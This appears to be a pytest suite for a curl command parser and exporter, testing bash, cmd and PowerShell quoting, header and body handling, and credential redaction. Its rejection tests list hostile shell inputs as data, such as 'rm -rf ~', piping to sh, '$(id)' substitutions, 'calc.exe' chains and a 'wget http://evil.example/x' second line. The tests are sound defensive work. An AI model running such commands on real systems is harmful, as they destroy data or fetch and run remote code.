"""curl command lines: shell dialects, option semantics, quoting, redaction, round trips."""
import ast
import base64
import builtins
import inspect
import json
import os
import re
import shlex
import shutil
import socket
import subprocess
import sys
import time

import pytest

from raven.importers.base import ImportedRequest
from raven.reqlab import curl as rc
from raven.reqlab.curl import (
    BODY_KINDS,
    MAX_COMMAND_CHARS,
    SHELLS,
    CurlExportError,
    CurlParseError,
    FileRef,
    FormField,
    ParsedCurl,
    parse_curl,
    to_curl,
    to_fetch_js,
    to_httpie,
    to_powershell_iwr,
    to_python_requests,
    to_raw_http,
)

# Fake secrets, assembled from pieces so that no credential-shaped literal exists.
TOKEN = "tok-" + "Zx9Qw7Lm" * 4
PASSWORD = "hunter2-" + "pw" * 6
SESSION = "sess-" + "a1b2c3" * 4
API_KEY = "key-" + "0f1e2d3c" * 3

NASTY = "it's \"quoted\" $HOME `id` $(id) \\ %PATH% ^ & | < > ( ) ! ; * ? ~ # \u00e9 \u0645\u0631\u062d\u0628\u0627 \u65e5\u672c\u8a9e"


def req(method="GET", url="https://example.com/", headers=None, body=None):
    return ImportedRequest(method=method, url=url, headers=dict(headers or {}), body=body, source="curl")


# --------------------------------------------------------------------------- #
# Independent reference decoders, written from the shells' documented rules
# (not from the module's code), used to check what an exported command passes.
# --------------------------------------------------------------------------- #

def ref_crt_argv(line):
    """Microsoft C runtime argv rules: backslashes only matter before a quote."""
    args, i, n = [], 0, len(line)
    while i < n:
        while i < n and line[i] in " \t":
            i += 1
        if i >= n:
            break
        arg, in_quotes = "", False
        while i < n:
            ch = line[i]
            if ch in " \t" and not in_quotes:
                break
            if ch == "\\":
                j = i
                while j < n and line[j] == "\\":
                    j += 1
                slashes = j - i
                if j < n and line[j] == '"':
                    arg += "\\" * (slashes // 2)
                    if slashes % 2:
                        arg += '"'
                        j += 1
                else:
                    arg += "\\" * slashes
                i = j
            elif ch == '"':
                if in_quotes and line[i + 1:i + 2] == '"':
                    arg += '"'
                    i += 2
                else:
                    in_quotes = not in_quotes
                    i += 1
            else:
                arg += ch
                i += 1
        args.append(arg)
    return args


def ref_cmd_argv(command):
    """cmd.exe caret removal, then the C runtime split.

    Every cmd metacharacter must arrive caret-escaped: a bare one fails the test.
    """
    line, i = "", 0
    while i < len(command):
        ch = command[i]
        if ch == "^":
            if command[i + 1] == "\n":
                line += command[i + 2]       # caret + line break joins lines, next char is literal
                i += 3
            else:
                line += command[i + 1]
                i += 2
        else:
            assert ch not in '"&|<>()%!\n', f"unescaped cmd metacharacter {ch!r}"
            line += ch
            i += 1
    return ref_crt_argv(line)


PS_SQ = "'\u2018\u2019\u201a\u201b"
PS_DQ = '"\u201c\u201d\u201e'
PS_ESC = {"0": "\0", "a": "\a", "b": "\b", "f": "\f", "n": "\n", "r": "\r", "t": "\t", "v": "\v"}


def ref_ps_argv(command):
    """PowerShell literals as the exporter writes them: bare option words and quoted values."""
    args, i, n = [], 0, len(command)
    while i < n:
        ch = command[i]
        if ch in " \n":
            i += 1
        elif ch == "`":
            assert command[i + 1] == "\n", "a bare backtick must be a line continuation"
            i += 2
        elif ch in PS_SQ:
            i, value = i + 1, ""
            while True:
                c = command[i]
                if c in PS_SQ:
                    if command[i + 1:i + 2] and command[i + 1] in PS_SQ:
                        value += command[i + 1]
                        i += 2
                        continue
                    i += 1
                    break
                value += c
                i += 1
            args.append(value)
        elif ch in PS_DQ:
            i, value = i + 1, ""
            while True:
                c = command[i]
                if c == "`":
                    value += PS_ESC.get(command[i + 1], command[i + 1])
                    i += 2
                elif c in PS_DQ:
                    i += 1
                    break
                else:
                    assert c != "$" and ord(c) >= 0x20, f"unescaped {c!r} in a double-quoted string"
                    value += c
                    i += 1
            args.append(value)
        else:
            j = i
            while j < n and command[j] not in " \n`":
                j += 1
            assert re.fullmatch(r"[A-Za-z.-]+", command[i:j]), f"unquoted value {command[i:j]!r}"
            args.append(command[i:j])
            i = j
    return args


# --------------------------------------------------------------------------- #
# Parsing: bash-style commands
# --------------------------------------------------------------------------- #

def test_simple_get_defaults():
    p = parse_curl("curl https://example.com/path?x=1")
    assert isinstance(p, ParsedCurl)
    assert (p.method, p.url, p.headers, p.body, p.body_kind) == ("GET", "https://example.com/path?x=1", (), None, "none")
    assert p.dialect == "bash" and p.warnings == ()
    assert p.flags == {
        "insecure": False, "follow_redirects": False, "compressed": False,
        "http_version": None, "proxy": None,
    }


def test_multiple_headers_keep_order_and_duplicates():
    p = parse_curl("curl https://e.com -H 'B: 2' -H 'A:1' --header 'B: 3' -H 'X-Trim:   padded  '")
    assert p.headers == (("B", "2"), ("A", "1"), ("B", "3"), ("X-Trim", "padded"))
    assert p.to_request().headers == {"B": "2, 3", "A": "1", "X-Trim": "padded"}


def test_header_special_forms():
    p = parse_curl("curl https://e.com -H 'X-Empty;' -H 'Accept:' -H 'no colon here' -H ': nameless'")
    assert p.headers == (("X-Empty", ""),)
    assert p.removed_headers == ("Accept",)
    assert sum("malformed -H" in w for w in p.warnings) == 1


def test_data_infers_post_and_default_content_type():
    p = parse_curl("curl https://e.com/login -d 'user=a' -d 'pw=b c' --data 'z=1'")
    assert p.method == "POST" and p.body == "user=a&pw=b c&z=1" and p.body_kind == "form"
    assert p.headers == (("Content-Type", "application/x-www-form-urlencoded"),)


def test_explicit_content_type_is_not_duplicated_and_sets_kind():
    p = parse_curl("""curl https://e.com -H 'content-type: text/xml' -d '<a/>'""")
    assert p.headers == (("content-type", "text/xml"),) and p.body_kind == "raw"
    p = parse_curl("""curl https://e.com -H 'Content-Type: application/vnd.api+json' -d '{}'""")
    assert p.body_kind == "json"
    p = parse_curl("curl https://e.com -H 'Content-Type:' -d 'x'")
    assert p.headers == () and p.removed_headers == ("Content-Type",) and p.body == "x"


def test_data_raw_keeps_at_sign_and_data_file_is_a_reference():
    p = parse_curl("curl https://e.com --data-raw '@not-a-file' ")
    assert p.body == "@not-a-file" and p.file_refs == ()
    p = parse_curl("curl https://e.com -d @/etc/passwd")
    assert p.body is None and p.body_kind == "binary-file-reference"
    assert p.file_refs == (FileRef("--data", "/etc/passwd"),)
    assert p.method == "POST" and any("not read" in w for w in p.warnings)
    p = parse_curl("curl https://e.com --data-binary @payload.bin -d 'a=1'")
    assert p.body == "a=1" and p.body_kind == "binary-file-reference"
    assert p.file_refs == (FileRef("--data-binary", "payload.bin"),)


def test_data_urlencode_forms():
    p = parse_curl(
        "curl https://e.com --data-urlencode 'q=a b&c=d' --data-urlencode '=x y/z' "
        "--data-urlencode 'plain text' --data-urlencode 'u=\u00e9~._-' --data-urlencode 'f@upload.txt'"
    )
    assert p.body == "q=a+b%26c%3Dd&x+y%2Fz&plain+text&u=%C3%A9~._-"
    assert p.file_refs == (FileRef("--data-urlencode", "upload.txt", "f"),)
    assert p.body_kind == "binary-file-reference"


def test_json_option_sets_headers_and_concatenates():
    p = parse_curl("""curl https://e.com/api --json '{"a":' --json '1}'""")
    assert p.method == "POST" and p.body == '{"a":1}' and p.body_kind == "json"
    assert p.headers == (("Content-Type", "application/json"), ("Accept", "application/json"))
    p = parse_curl("""curl https://e.com/api -H 'Accept: text/plain' --json '{}'""")
    assert p.headers == (("Accept", "text/plain"), ("Content-Type", "application/json"))


def test_form_fields_and_file_references():
    p = parse_curl(
        "curl https://e.com/upload -F 'name=Ada;type=text/plain' -F 'doc=@/tmp/a b.pdf;type=application/pdf;filename=x.pdf' "
        "-F 'note=<notes.txt' --form-string 'literal=@keep;type=no' -F 'semi=a;b'"
    )
    assert p.method == "POST" and p.body is None and p.body_kind == "multipart"
    assert p.form == (
        FormField("name", value="Ada", content_type="text/plain"),
        FormField("doc", file="/tmp/a b.pdf", upload=True, content_type="application/pdf", filename="x.pdf"),
        FormField("note", file="notes.txt", upload=False),
        FormField("literal", value="@keep;type=no"),
        FormField("semi", value="a;b"),
    )
    assert p.file_refs == (FileRef("--form", "/tmp/a b.pdf", "doc"), FileRef("--form", "notes.txt", "note"))
    assert not any(n.lower() == "content-type" for n, _ in p.headers)
    assert p.to_dict()["form"][1]["file"] == "/tmp/a b.pdf"


@pytest.mark.parametrize("command, method", [
    ("curl -X DELETE https://e.com/1", "DELETE"),
    ("curl -XPATCH https://e.com/1 -d x", "PATCH"),
    ("curl --request purge https://e.com/1", "purge"),
    ("curl -I https://e.com/", "HEAD"),
    ("curl --head https://e.com/", "HEAD"),
    ("curl -X OPTIONS -I https://e.com/", "OPTIONS"),
    ("curl -T file.bin https://e.com/up", "PUT"),
    ("curl https://e.com/ -F a=b", "POST"),
    ("curl https://e.com/", "GET"),
])
def test_method_inference(command, method):
    assert parse_curl(command).method == method


def test_get_flag_moves_data_to_query_string():
    p = parse_curl("curl -G https://e.com/s -d 'q=one two' --data-urlencode 'r=a&b'")
    assert (p.method, p.url, p.body, p.body_kind) == ("GET", "https://e.com/s?q=one two&r=a%26b", None, "none")
    assert p.headers == ()
    p = parse_curl("curl --get 'https://e.com/s?x=1#frag' -d y=2 -I")
    assert (p.method, p.url) == ("HEAD", "https://e.com/s?x=1&y=2#frag")


def test_basic_auth_user_and_redacted_password():
    p = parse_curl(f"curl -u 'alice:{PASSWORD}' https://e.com/")
    assert p.basic_auth_user == "alice" and p.basic_auth_password == PASSWORD
    expected = base64.b64encode(f"alice:{PASSWORD}".encode()).decode()
    assert p.headers == (("Authorization", "Basic " + expected),)
    for dump in (p.to_dict(), p.to_dict(redact=False)):
        assert dump["basic_auth"] == {"user": "alice", "password": "<REDACTED_PASSWORD>"}
    assert PASSWORD not in json.dumps(p.to_dict()) and expected not in json.dumps(p.to_dict())
    assert PASSWORD not in repr(p) and expected not in repr(p)
    p = parse_curl("curl --user bob https://e.com/")
    assert (p.basic_auth_user, p.basic_auth_password, p.headers) == ("bob", None, ())
    assert p.to_dict()["basic_auth"] == {"user": "bob", "password": None}


def test_cookie_string_and_cookie_file():
    p = parse_curl("curl https://e.com -b 'sid=abc; theme=dark;flag' -H 'Cookie: extra=1'")
    assert p.headers == (("Cookie", "extra=1"), ("Cookie", "sid=abc; theme=dark;flag"))
    assert p.cookies == (("extra", "1"), ("sid", "abc"), ("theme", "dark"), ("flag", ""))
    assert p.to_request().headers == {"Cookie": "extra=1; sid=abc; theme=dark;flag"}
    p = parse_curl("curl https://e.com --cookie cookies.txt")
    assert p.cookie_file == "cookies.txt" and p.cookies == () and p.headers == ()
    assert p.file_refs == (FileRef("--cookie", "cookies.txt"),)


def test_user_agent_referer_and_explicit_header_wins():
    p = parse_curl("curl https://e.com -A 'Agent/1.0 (x)' -e 'https://ref.example/;auto'")
    assert p.headers == (("User-Agent", "Agent/1.0 (x)"), ("Referer", "https://ref.example/"))
    p = parse_curl("curl https://e.com -A ignored -H 'user-agent: wins'")
    assert p.headers == (("user-agent", "wins"),)


def test_flags_insecure_location_compressed_http_version_proxy():
    p = parse_curl("curl -k -L --compressed --http2 -x http://127.0.0.1:8080 https://e.com/")
    assert p.flags == {
        "insecure": True, "follow_redirects": True, "compressed": True,
        "http_version": "2", "proxy": "http://127.0.0.1:8080",
    }
    p = parse_curl("curl --insecure --location --http1.1 --proxy socks5h://p:1080 --no-compressed https://e.com/")
    assert (p.insecure, p.follow_redirects, p.compressed, p.http_version, p.proxy) == (
        True, True, False, "1.1", "socks5h://p:1080")
    assert p.warnings == ()


def test_combined_short_flags_and_attached_values():
    p = parse_curl("curl -sSLk -XPOST -H'A: 1' -sd 'x=1' https://e.com/")
    assert (p.method, p.body, p.insecure, p.follow_redirects) == ("POST", "x=1", True, True)
    assert p.headers[0] == ("A", "1") and p.warnings == ()


def test_url_option_extra_urls_and_missing_scheme():
    p = parse_curl("curl --url https://e.com/a https://e.com/b")
    assert p.url == "https://e.com/a" and p.extra_urls == ("https://e.com/b",)
    assert any("more than one URL" in w for w in p.warnings)
    p = parse_curl("curl example.com/x")
    assert p.url == "http://example.com/x" and any("no scheme" in w for w in p.warnings)
    p = parse_curl("curl ftp://example.com/x")
    assert any("http or https" in w for w in p.warnings)


def test_unsupported_options_are_listed_without_their_values():
    p = parse_curl(
        f"curl https://e.com/ --max-time 30 -o out.bin --proxy-user 'u:{PASSWORD}' --retry 3 "
        f"--made-up-flag --weird={TOKEN} -q -w '%{{http_code}}'"
    )
    assert p.url == "https://e.com/" and p.extra_urls == ()
    joined = " | ".join(p.warnings)
    for name in ("--max-time", "-o", "--proxy-user", "--retry", "--made-up-flag", "--weird", "-q", "-w"):
        assert name in joined
    assert PASSWORD not in joined and TOKEN not in joined and "out.bin" not in joined and "30" not in joined


def test_next_stops_parsing_and_double_dash_ends_options():
    p = parse_curl("curl https://e.com/a -H 'A: 1' --next https://e.com/b -H 'B: 2'")
    assert p.url == "https://e.com/a" and p.headers == (("A", "1"),)
    assert any("--next" in w for w in p.warnings)
    p = parse_curl("curl -- -k")
    assert p.url == "http://-k" and p.insecure is False


def test_oauth2_bearer_becomes_authorization_header():
    p = parse_curl(f"curl https://e.com --oauth2-bearer {TOKEN}")
    assert p.headers == (("Authorization", "Bearer " + TOKEN),)
    assert TOKEN not in json.dumps(p.to_dict())


def test_backslash_line_continuations_with_lf_and_crlf():
    command = "curl 'https://e.com/a' \\\n  -H 'A: 1' \\\r\n  -H 'B: 2' \\\n"
    p = parse_curl(command)
    assert p.headers == (("A", "1"), ("B", "2")) and p.dialect == "bash"


def test_chrome_copy_as_curl_bash_with_ansi_c_quoting():
    command = (
        "curl 'https://example.com/api/items?x=1&y=2' \\\n"
        "  -H 'accept: application/json' \\\n"
        "  -H 'content-type: application/json' \\\n"
        "  -b 'sid=abc123; theme=dark' \\\n"
        "  --data-raw $'{\"name\":\"it\\'s\",\"note\":\"line1\\\\nline2\\u0021\"}' \\\n"
        "  --compressed"
    )
    p = parse_curl(command)
    assert p.dialect == "bash" and p.method == "POST" and p.compressed is True
    assert p.url == "https://example.com/api/items?x=1&y=2"
    assert p.body == '{"name":"it\'s","note":"line1\\nline2!"}' and p.body_kind == "json"
    assert json.loads(p.body) == {"name": "it's", "note": "line1\nline2!"}
    assert p.cookies == (("sid", "abc123"), ("theme", "dark"))


def test_ansi_c_escapes_decode_like_bash():
    p = parse_curl(
        r"""curl https://e.com --data-raw $'a\tb\n\x41\101\u00e9\U0001D11E\e\cA\\\'\"\?\z' """
    )
    assert p.body == "a\tb\nAA\u00e9\U0001D11E\x1b\x01\\'\"?\\z"
    # \x bytes form UTF-8 sequences; invalid ones make the body bytes.
    assert parse_curl(r"curl https://e.com --data-raw $'\xc3\xa9'").body == "\u00e9"
    binary = parse_curl(r"curl https://e.com --data-binary $'\xff\xfe ok'")
    assert binary.body == b"\xff\xfe ok" and binary.body_text == "\ufffd\ufffd ok"
    assert binary.to_dict()["body_base64"] == base64.b64encode(b"\xff\xfe ok").decode()
    assert binary.to_request().tags == ("binary-body",)
    pair = parse_curl(r"curl https://e.com --data-raw $'\ud800\udf48'")
    assert pair.body == "\U00010348"
    cut = parse_curl(r"curl https://e.com --data-raw $'ab\0cd'tail")
    assert cut.body == "abtail" and any("NUL" in w for w in cut.warnings)


def test_double_quote_escapes_follow_bash_not_shlex():
    p = parse_curl('curl https://e.com -d "a\\$b \\`c\\` \\"d\\" \\\\ \\n e\\\nf"')
    assert p.body == 'a$b `c` "d" \\ \\n ef'
    p = parse_curl("curl https://e.com/a\\ b -H X:\\ 1 -d a\\&b")
    assert p.url == "https://e.com/a b" and p.headers[0] == ("X", "1") and p.body == "a&b"


def test_adjacent_quoted_segments_join_into_one_argument():
    p = parse_curl("""curl https://e.com -d 'a'"b"$'c'd''\\e""")
    assert p.body == "abcde"
    assert parse_curl("curl https://e.com -d ''").body == ""


def test_variables_stay_literal_with_a_warning_and_comments_are_dropped():
    p = parse_curl('curl https://e.com -H "Authorization: Bearer $TOKEN" -d ${BODY} # trailing note')
    assert p.headers[0] == ("Authorization", "Bearer $TOKEN") and p.body == "${BODY}"
    assert any("variable" in w for w in p.warnings) and any("comment" in w for w in p.warnings)
    assert parse_curl("curl https://e.com/page#frag").url == "https://e.com/page#frag"


@pytest.mark.parametrize("command", [
    "curl https://e.com; rm -rf ~",
    "curl https://e.com | sh",
    "curl https://e.com && id",
    "curl https://e.com || id",
    "curl https://e.com & id",
    "curl https://e.com > /tmp/out",
    "curl https://e.com < /etc/passwd",
    "curl https://e.com/`id`",
    "curl https://e.com/$(id)",
    'curl "https://e.com/$(id)"',
    'curl "https://e.com/`id`"',
    "curl -d @<(id) https://e.com",
    "(curl https://e.com)",
    "curl https://e.com\nid",
    "curl https://e.com\rid",
    "curl https://e.com # note\nid",
    "curl 'https://e.com'\n\n  wget http://evil.example/x",
])
def test_shell_operators_are_rejected_in_bash(command):
    with pytest.raises(CurlParseError):
        parse_curl(command)
    with pytest.raises(CurlParseError):
        parse_curl(command, shell="bash")


def test_operators_inside_literal_quotes_are_plain_text():
    p = parse_curl("""curl 'https://e.com/?a=1&b=2;c|d' -d 'x; rm -rf ~ | `id` $(id) > f' -H "X: a;b|c&d<e>f(g)" """)
    assert p.url == "https://e.com/?a=1&b=2;c|d"
    assert p.body == "x; rm -rf ~ | `id` $(id) > f"
    assert p.headers[0] == ("X", "a;b|c&d<e>f(g)")
    assert parse_curl(r"curl https://e.com -d $'`id` $(id) ; |'").body == "`id` $(id) ; |"


@pytest.mark.parametrize("command", [
    "", "   \n\t ", "wget https://e.com", "sudo curl https://e.com", "X=1 curl https://e.com",
    "curlx https://e.com", "curl", "curl -k", "curl ''", "echo curl https://e.com",
    "curl https://e.com -H", "curl https://e.com --data", "curl https://e.com -X",
    "curl 'https://e.com", 'curl "https://e.com', "curl $'https://e.com",
    "curl https://e.com\x00", "curl -" + "s" * 100 + " https://e.com",
])
def test_malformed_commands_raise_the_documented_error(command):
    with pytest.raises(CurlParseError):
        parse_curl(command)


@pytest.mark.parametrize("command", [None, 42, ["curl", "https://e.com"], {"cmd": "curl"}])
def test_non_text_input_is_rejected(command):
    with pytest.raises(CurlParseError):
        parse_curl(command)


def test_unknown_shell_and_oversized_input_are_rejected():
    with pytest.raises(CurlParseError):
        parse_curl("curl https://e.com", shell="fish")
    with pytest.raises(CurlParseError):
        parse_curl("curl https://e.com -d '" + "a" * MAX_COMMAND_CHARS + "'")
    with pytest.raises(CurlParseError):
        parse_curl("curl " + "a " * 20_000)


def test_bytes_input_and_program_paths_are_accepted():
    assert parse_curl(b"curl https://e.com/\xc3\xa9").url == "https://e.com/\u00e9"
    assert parse_curl("/usr/bin/curl https://e.com/").url == "https://e.com/"
    assert parse_curl("\ufeff  curl https://e.com/").url == "https://e.com/"
    assert parse_curl(r"C:\Windows\System32\curl.exe https://e.com/", shell="cmd").url == "https://e.com/"


# --------------------------------------------------------------------------- #
# Parsing: Windows cmd
# --------------------------------------------------------------------------- #

CHROME_CMD = (
    'curl ^"https://example.com/api/items?x=1^&y=2^" ^\n'
    '  -H ^"accept: application/json^" ^\n'
    '  -H ^"content-type: application/json^" ^\n'
    '  -H ^"sec-ch-ua: ^\\^"Chromium^\\^";v=^\\^"140^\\^"^" ^\n'
    '  --data-raw ^"^{^\\^"name^\\^":^\\^"a b^\\^",^\\^"pct^\\^":^\\^"100^%^\\^"^}^" ^\n'
    '  --compressed'
)


def test_chrome_copy_as_curl_cmd():
    p = parse_curl(CHROME_CMD)
    assert p.dialect == "cmd" and p.method == "POST" and p.compressed is True
    assert p.url == "https://example.com/api/items?x=1&y=2"
    assert p.headers == (
        ("accept", "application/json"),
        ("content-type", "application/json"),
        ("sec-ch-ua", '"Chromium";v="140"'),
    )
    assert json.loads(p.body) == {"name": "a b", "pct": "100%"}
    assert parse_curl(CHROME_CMD.replace("\n", "\r\n")).to_dict() == p.to_dict()


def test_cmd_plain_quotes_caret_continuation_and_literal_newline():
    p = parse_curl('curl "https://e.com/a?x=1&y=2" ^\n  -H "A: b ^ c" ^\n  -d "{\\"k\\": \\"v w\\"}"')
    assert p.dialect == "cmd" and p.url == "https://e.com/a?x=1&y=2"
    assert p.headers[0] == ("A", "b ^ c") and p.body == '{"k": "v w"}'
    # Caret, line break, line break is how a literal line break is written.
    p = parse_curl('curl ^"https://e.com^" --data-raw ^"line1^\n\nline2^"')
    assert p.dialect == "cmd" and p.body == "line1\nline2"


def test_cmd_runtime_backslash_rules():
    p = parse_curl(r'curl "https://e.com" -d "C:\dir\file" -H "P: a\\b" -H "Q: tail\\" -H "R: say \"hi\"" -H "S: x""y"', shell="cmd")
    assert p.body == r"C:\dir\file"
    assert p.headers[:4] == (("P", r"a\\b"), ("Q", "tail\\"), ("R", 'say "hi"'), ("S", 'x"y'))
    # Single quotes are not quotes for cmd.
    assert parse_curl("curl.exe 'https://e.com/x'", shell="cmd").url == "http://'https://e.com/x'"


@pytest.mark.parametrize("command", [
    'curl ^"https://e.com^" & calc.exe',
    'curl ^"https://e.com^" && calc.exe',
    'curl ^"https://e.com^" | more',
    'curl ^"https://e.com^" > out.txt',
    'curl ^"https://e.com^" < in.txt',
    'curl ^"https://e.com^"\ncalc.exe',
    'curl ^"https://e.com',
])
def test_cmd_operators_and_second_lines_are_rejected(command):
    with pytest.raises(CurlParseError):
        parse_curl(command, shell="cmd")
    with pytest.raises(CurlParseError):
        parse_curl(command)


def test_cmd_quote_does_not_span_a_line_break():
    # cmd ends a quoted string at the line break, so the second line would run.
    with pytest.raises(CurlParseError):
        parse_curl('curl "https://e.com\ncalc.exe"', shell="cmd")


def test_cmd_escaped_and_quoted_metacharacters_are_literal():
    p = parse_curl('curl ^"https://e.com/?a=1^&b=2^" -d "x & y | z > w" -H ^"V: %USERNAME%^"')
    assert p.url == "https://e.com/?a=1&b=2" and p.body == "x & y | z > w"
    assert ("V", "%USERNAME%") in p.headers
    assert any("%NAME%" in w for w in p.warnings)


# --------------------------------------------------------------------------- #
# Parsing: PowerShell
# --------------------------------------------------------------------------- #

def test_powershell_backtick_continuations_and_quote_doubling():
    command = (
        "curl.exe -X POST 'https://e.com/a?x=1&y=2' `\n"
        "  -H 'X-It: it''s' `\r\n"
        "  -H \"X-Dq: say \"\"hi\"\" `$5 ``tick`` a`tb\" `\n"
        "  -d '{\"k\": \"v\"}'"
    )
    p = parse_curl(command)
    assert p.dialect == "powershell" and p.method == "POST"
    assert p.url == "https://e.com/a?x=1&y=2"
    assert p.headers[:2] == (("X-It", "it's"), ("X-Dq", 'say "hi" $5 `tick` a\tb'))
    assert p.body == '{"k": "v"}'


def test_powershell_typographic_quotes_are_quotes():
    p = parse_curl("curl.exe \u2018https://e.com/a b\u2019 -H \u201cA: 1; 2\u201d", shell="powershell")
    assert p.url == "https://e.com/a b" and p.headers == (("A", "1; 2"),)
    # A typographic quote closes the string, so what follows is not protected.
    with pytest.raises(CurlParseError):
        parse_curl("curl.exe \"https://e.com/\u201d ; calc ; \u201c\"", shell="powershell")


@pytest.mark.parametrize("command", [
    "curl.exe 'https://e.com' ; calc",
    "curl.exe 'https://e.com' | Out-File x",
    "curl.exe 'https://e.com' > x",
    "curl.exe 'https://e.com' & calc",
    "curl.exe \"https://e.com/$(calc)\"",
    "curl.exe https://e.com/$(calc)",
    "curl.exe (calc)",
    "curl.exe { calc }",
    "curl.exe 'https://e.com'\ncalc",
    "curl.exe --% https://e.com",
    "curl.exe @'\nhttps://e.com\n'@",
    "curl.exe 'https://e.com",
])
def test_powershell_operators_are_rejected(command):
    with pytest.raises(CurlParseError):
        parse_curl(command, shell="powershell")


def test_powershell_details():
    p = parse_curl("curl.exe -d \"a `u{41} $env:X\" 'https://e.com' # note", shell="powershell")
    assert p.body == "a A $env:X" and p.url == "https://e.com"
    assert any("variable" in w for w in p.warnings) and any("comment" in w for w in p.warnings)
    # A leading quoted string is an argument of its own in PowerShell.
    p = parse_curl("curl.exe 'https://e.com/a'https://e.com/b", shell="powershell")
    assert p.url == "https://e.com/a" and p.extra_urls == ("https://e.com/b",)
    assert parse_curl("curl.exe -H'A: 1' https://e.com", shell="powershell").headers == (("A", "1"),)


@pytest.mark.parametrize("command, dialect", [
    ("curl https://e.com -H 'a: b'", "bash"),
    ("curl 'https://e.com' \\\n -H 'a: ^\"b'", "bash"),
    ("curl https://e.com -d 'tick `\n and caret ^\n inside quotes'", "bash"),
    ('curl ^"https://e.com^"', "cmd"),
    ('curl "https://e.com" ^\n -H "a: b"', "cmd"),
    ('curl.exe "https://e.com" -H "it\'s: fine"', "cmd"),
    ("curl 'https://e.com' `\n -H 'a: b'", "powershell"),
    ("curl.exe 'https://e.com'", "powershell"),
    ('curl.exe "https://e.com" `\n -H "a: b"', "powershell"),
])
def test_dialect_detection(command, dialect):
    assert parse_curl(command).dialect == dialect


# --------------------------------------------------------------------------- #
# Exporters: quoting per shell
# --------------------------------------------------------------------------- #

def test_bash_export_layout():
    out = to_curl(req("POST", "https://e.com/a?x=1&y=2", {"Content-Type": "application/json", "X-A": "b"}, '{"k":1}'))
    assert out == (
        "curl 'https://e.com/a?x=1&y=2' \\\n"
        "  -H 'Content-Type: application/json' \\\n"
        "  -H 'X-A: b' \\\n"
        "  --data-raw '{\"k\":1}'"
    )
    one = to_curl(req("DELETE", "https://e.com/1"), multiline=False)
    assert one == "curl -X DELETE 'https://e.com/1'"
    assert to_curl(req("HEAD", "https://e.com/")) == "curl --head 'https://e.com/'"
    assert to_curl(req("GET", "https://e.com/")) == "curl 'https://e.com/'"


def test_bash_quoting_round_trips_through_shlex_split():
    body = NASTY + "\nsecond line\n'single' \"double\""
    out = to_curl(req("PUT", "https://e.com/p?q='x'&r=$1", {"X-Nasty": NASTY}, body))
    argv = shlex.split(out.replace(" \\\n  ", " "))
    assert argv == [
        "curl", "-X", "PUT", "https://e.com/p?q='x'&r=$1",
        "-H", "X-Nasty: " + NASTY,
        "-H", "Content-Type:",
        "--data-raw", body,
    ]


def test_bash_control_characters_use_ansi_c_quoting():
    body = "tab\there\r\n\x1b[31mred\x00"[:-1] + " bang! it's \\ \u202e rtl \x7f"
    out = to_curl(req("POST", "https://e.com/", {"Content-Type": "text/plain"}, body))
    data_line = out.split("\n")[-1]
    assert data_line.startswith("  --data-raw $'") and "\\x21" in data_line and "\\t" in data_line
    assert not re.search("[\x00-\x1f\x7f\u202e]", data_line)
    assert parse_curl(out).body == body
    single = to_curl(req("POST", "https://e.com/", {}, "a\nb"), multiline=False)
    assert "\n" not in single and parse_curl(single).body == "a\nb"


BASH = shutil.which("bash")


@pytest.mark.skipif(BASH is None or sys.platform == "win32", reason="needs a POSIX bash")
@pytest.mark.parametrize("multiline", [True, False])
@pytest.mark.parametrize("value", [
    NASTY,
    "line1\nline2\n\n'q' \"d\" \\",
    "tab\there\r\n\x1b[0m \x01 \x7f bang!",
    "$(echo INJECTED) `echo INJECTED` ${HOME} !! \\$x",
    "\u2018smart\u2019 \u202eabc \u2028 \U00010348",
    "",
    "'",
    "\\",
])
def test_bash_export_passes_values_unchanged_through_a_real_bash(value, multiline):
    """bash runs the exported command with ``curl`` replaced by a function that
    prints its arguments: no curl binary is started and nothing is sent."""
    header = " ".join(value.replace("\r", " ").replace("\n", " ").split(" ")).strip(" \t")
    request = req("POST", "https://e.com/a?x=1&y='2'", {"X-V": header, "Content-Type": "text/plain"}, value)
    command = to_curl(request, multiline=multiline)
    script = "set -f\ncurl() { printf '%s\\0' \"$@\"; }\n" + command + "\n"
    done = subprocess.run(
        [BASH, "--noprofile", "--norc", "-c", script],
        capture_output=True, timeout=30, env={"PATH": os.defpath, "LC_ALL": "C.UTF-8"},
    )
    argv = [a.decode("utf-8") for a in done.stdout.split(b"\0")[:-1]]
    expected = ["https://e.com/a?x=1&y='2'", "-H", "X-V: " + header if header else "X-V;",
                "-H", "Content-Type: text/plain", "--data-raw", value]
    assert done.returncode == 0 and argv == expected
    assert b"INJECTED" not in done.stdout.replace(b"echo INJECTED", b"")


def test_reference_runtime_splitter_agrees_with_the_standard_library():
    for value in [NASTY, "", "a b", 'say "hi"', "tail\\", 'x\\"y', "\\\\", 'a\\\\"b c', "tab\there"]:
        line = subprocess.list2cmdline(["prog", value, "last arg"])
        assert ref_crt_argv(line) == ["prog", value, "last arg"]


@pytest.mark.parametrize("value", [
    NASTY,
    'say "hi" and \\"escaped\\" and trailing\\',
    "\\", "\\\\", '"', '""', 'a\\\\"', "",
    "100% %PATH% %TEMP%x ^ ^^ !VAR! & | < > ( ) @ ,;=",
    "line1\nline2\n\nline4",
    "ends with caret^", "ends with quote\"", "back\\\nslash before newline",
])
def test_cmd_export_passes_values_unchanged(value):
    header = " ".join(value.split("\n")).strip()
    request = req("POST", "https://e.com/a?x=1&y=2%20z", {"X-V": header, "Content-Type": "text/plain"}, value)
    for multiline in (True, False):
        command = to_curl(request, shell="cmd", multiline=multiline)
        expected = ["curl", "https://e.com/a?x=1&y=2%20z", "-H", "X-V: " + header if header else "X-V;",
                    "-H", "Content-Type: text/plain", "--data-raw", value]
        assert ref_cmd_argv(command) == expected
        parsed = parse_curl(command)
        assert parsed.dialect == "cmd" and parsed.body == value and parsed.warnings == ()


def test_cmd_export_layout_and_limits():
    out = to_curl(req("POST", "https://e.com/?a=1&b=2", {"X-A": 'q"1'}, "50%"), shell="cmd")
    assert out == (
        'curl ^"https://e.com/?a=1^&b=2^" ^\n'
        '  -H ^"X-A: q\\^"1^" ^\n'
        '  -H ^"Content-Type:^" ^\n'
        '  --data-raw ^"50^%^"'
    )
    # A caret after each "%" keeps cmd from expanding %NAME%, %NAME:~0,3% or %NAME:a=b%.
    out = to_curl(req("GET", "https://e.com/", {"X-P": "%PATH% %PATH:a=b% 5%% %"}), shell="cmd", multiline=False)
    assert out == 'curl ^"https://e.com/^" -H ^"X-P: ^%^PATH^%^ ^%^PATH:a=b^%^ 5^%^%^ ^%^"'
    assert not re.search(r"%[^^]", out)
    assert parse_curl(out).headers == (("X-P", "%PATH% %PATH:a=b% 5%% %"),)
